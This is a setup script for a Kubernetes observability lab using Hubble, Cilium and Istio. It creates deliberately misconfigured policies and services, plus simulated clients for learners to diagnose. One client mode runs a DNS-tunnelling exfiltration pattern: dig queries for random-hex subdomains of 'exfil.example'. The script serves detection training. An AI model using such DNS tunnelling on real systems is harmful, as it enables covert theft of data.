#!/usr/bin/env bash
# Chapter 71 lab: Hubble exports every flow, CoreDNS and the sidecars log
# nothing, and among the clients is one that is denied, one that uses an old
# policy, and one that sends data out through DNS.
set -euo pipefail
here="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=/dev/null
source "${here}/../../../tools/lib.sh"
# shellcheck source=/dev/null
source "${here}/lab.env"
# shellcheck source=/dev/null
source "${here}/common.sh"

require_cmd python3
cluster_require "$LAB_PROFILE"
for ns in "${NAMESPACES[@]}"; do lab_teardown_ns "$ns"; done
save_corefile
restore_corefile
install_istio
kind_preload "$NETSHOOT_IMAGE" "$AGNHOST_IMAGE"
hubble_lab
lab_course_reset "$LAB_ANSWERS" .
mkdir -p "$STATE"

# Who does what: new each setup.
mapfile -t who < <(printf '%s\n' "${CLIENTS[@]}" | shuf)
echo "${who[0]}" >"${STATE}/denied"
echo "${who[1]}" >"${STATE}/legacy"
echo "${who[2]}" >"${STATE}/tunnel"
mapfile -t broken < <(printf '%s\n' pay mail search | shuf)
printf '%s\n' "${broken[0]} UH" "${broken[1]} NC" "${broken[2]} FI" >"${STATE}/flags"

for ns in "${NAMESPACES[@]}"; do lab_create_ns "$ns"; done
kubectl label namespace "$SHOP" istio-injection=enabled >/dev/null

# server <name> <port>...: agnhost, one container per port.
server() {
  local name=$1 p; shift
  cat <<YAML
---
apiVersion: apps/v1
kind: Deployment
metadata: {name: ${name}}
spec:
  replicas: 1
  selector: {matchLabels: {app: ${name}}}
  template:
    metadata: {labels: {app: ${name}}}
    spec:
      terminationGracePeriodSeconds: 1
      containers:
YAML
  for p in "$@"; do
    cat <<YAML
        - name: p${p}
          image: ${AGNHOST_IMAGE}
          args: [netexec, --http-port=${p}, --udp-port=$((p + 1))]
          ports: [{containerPort: ${p}}]
          readinessProbe: {httpGet: {path: /healthz, port: ${p}}}
YAML
  done
}
# service <name> <selector app> <port>:<target port>...
service() {
  local name=$1 app=$2 p; shift 2
  printf -- '---\napiVersion: v1\nkind: Service\nmetadata: {name: %s}\nspec:\n  selector: {app: %s}\n  ports:\n' "$name" "$app"
  for p in "$@"; do printf '    - {name: http-%s, port: %s, targetPort: %s}\n' "${p%:*}" "${p%:*}" "${p#*:}"; done
}
# shell <name> <mode> [<more labels>]: netshoot, running run.sh in that mode.
shell() {
  cat <<YAML
---
apiVersion: apps/v1
kind: Deployment
metadata: {name: $1}
spec:
  replicas: 1
  selector: {matchLabels: {app: $1}}
  template:
    metadata: {labels: {app: $1${3:+, $3}}}
    spec:
      terminationGracePeriodSeconds: 0
      containers:
        - name: shell
          image: ${NETSHOOT_IMAGE}
          command: ["sh", "/run/lab/run.sh"]
          env: [{name: MODE, value: "$2"}]
          volumeMounts: [{name: run, mountPath: /run/lab}]
      volumes: [{name: run, configMap: {name: run}}]
YAML
}

for ns in "${NAMESPACES[@]}"; do
  kubectl -n "$ns" create configmap run --from-file=run.sh=/dev/stdin >/dev/null <<'SH'
hex() { head -c "$1" /dev/urandom | od -An -tx1 | tr -d ' \n'; }
get() { curl -s -o /dev/null -m 1 "$1" </dev/null; }
case "$MODE" in
  0) exec sleep infinity ;;
  1) f() { get http://db:8080/; } ;;
  2) f() { get http://db:8080/; get http://db:9090/; } ;;
  3) f() { get http://api/status; dig +tries=1 +time=1 "$(hex 20).t.exfil.example" </dev/null >/dev/null; } ;;
  4) f() { get http://db:8080/; get "http://api/login?user=web&token=$(hex 8)"; } ;;
  5) f() { for s in cart pay mail search; do get "http://$s/"; done; } ;;
  6) f() { get http://ledger/; } ;;
esac
while true; do f; sleep 2; done
SH
done

{
  server db 8080 9090
  service db db 8080:8080 9090:9090
  server api 8080
  service api api 80:8080
  shell web 4 "role: client"
  shell "${who[0]}" 1
  shell "${who[1]}" 2 "role: client"
  shell "${who[2]}" 3
  shell "${who[3]}" 1 "role: client"
  shell tools 0
  cat <<'YAML'
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: {name: db-clients}
spec:
  podSelector: {matchLabels: {app: db}}
  ingress: [{from: [{podSelector: {matchLabels: {role: client}}}], ports: [{port: 8080}]}]
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: {name: legacy-access}
spec:
  podSelector: {matchLabels: {app: db}}
  ingress: [{from: [{podSelector: {matchLabels: {role: client}}}], ports: [{port: 9090}]}]
---
apiVersion: cilium.io/v2
kind: CiliumNetworkPolicy
metadata: {name: api-http}
spec:
  endpointSelector: {matchLabels: {app: api}}
  ingress:
    - fromEndpoints: [{}]
      toPorts:
        - ports: [{port: "8080", protocol: TCP}]
          rules: {http: [{}]}
YAML
} | kubectl -n "$BANK" apply -f - >/dev/null

mesh() {
  server backend 8080
  service cart backend 80:8080
  service "${broken[0]}" "${broken[0]}" 80:8080
  service "${broken[1]}" backend 80:8080
  service "${broken[2]}" backend 80:8080
  cat <<YAML
---
apiVersion: networking.istio.io/v1
kind: VirtualService
metadata: {name: ${broken[1]}}
spec: {hosts: [${broken[1]}], http: [{route: [{destination: {host: ${broken[1]}, subset: v2}}]}]}
---
apiVersion: networking.istio.io/v1
kind: VirtualService
metadata: {name: ${broken[2]}}
spec:
  hosts: [${broken[2]}]
  http:
    - fault: {abort: {percentage: {value: 100}, httpStatus: 503}}
      route: [{destination: {host: ${broken[2]}}}]
YAML
  shell loadgen 5
  shell client 0
  shell prober 6 'sidecar.istio.io/inject: "false"'
  server ledger 8080 | sed 's/labels: {app: ledger}/labels: {app: ledger, sidecar.istio.io\/inject: "false"}/'
  service ledger ledger 80:8080
  cat <<'YAML'
---
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: {name: ledger}
spec: {podSelector: {matchLabels: {app: ledger}}, policyTypes: [Ingress]}
YAML
}
apply_mesh() { mesh | kubectl -n "$SHOP" apply -f -; }
wait_for "istiod to accept the VirtualServices" 60 apply_mesh

for ns in "${NAMESPACES[@]}"; do
  kubectl -n "$ns" rollout status deployment --timeout=300s >/dev/null
done
info "ready: Hubble exports to ${FLOWS}/all.log on every node; answers go in ${LAB_ANSWERS}"
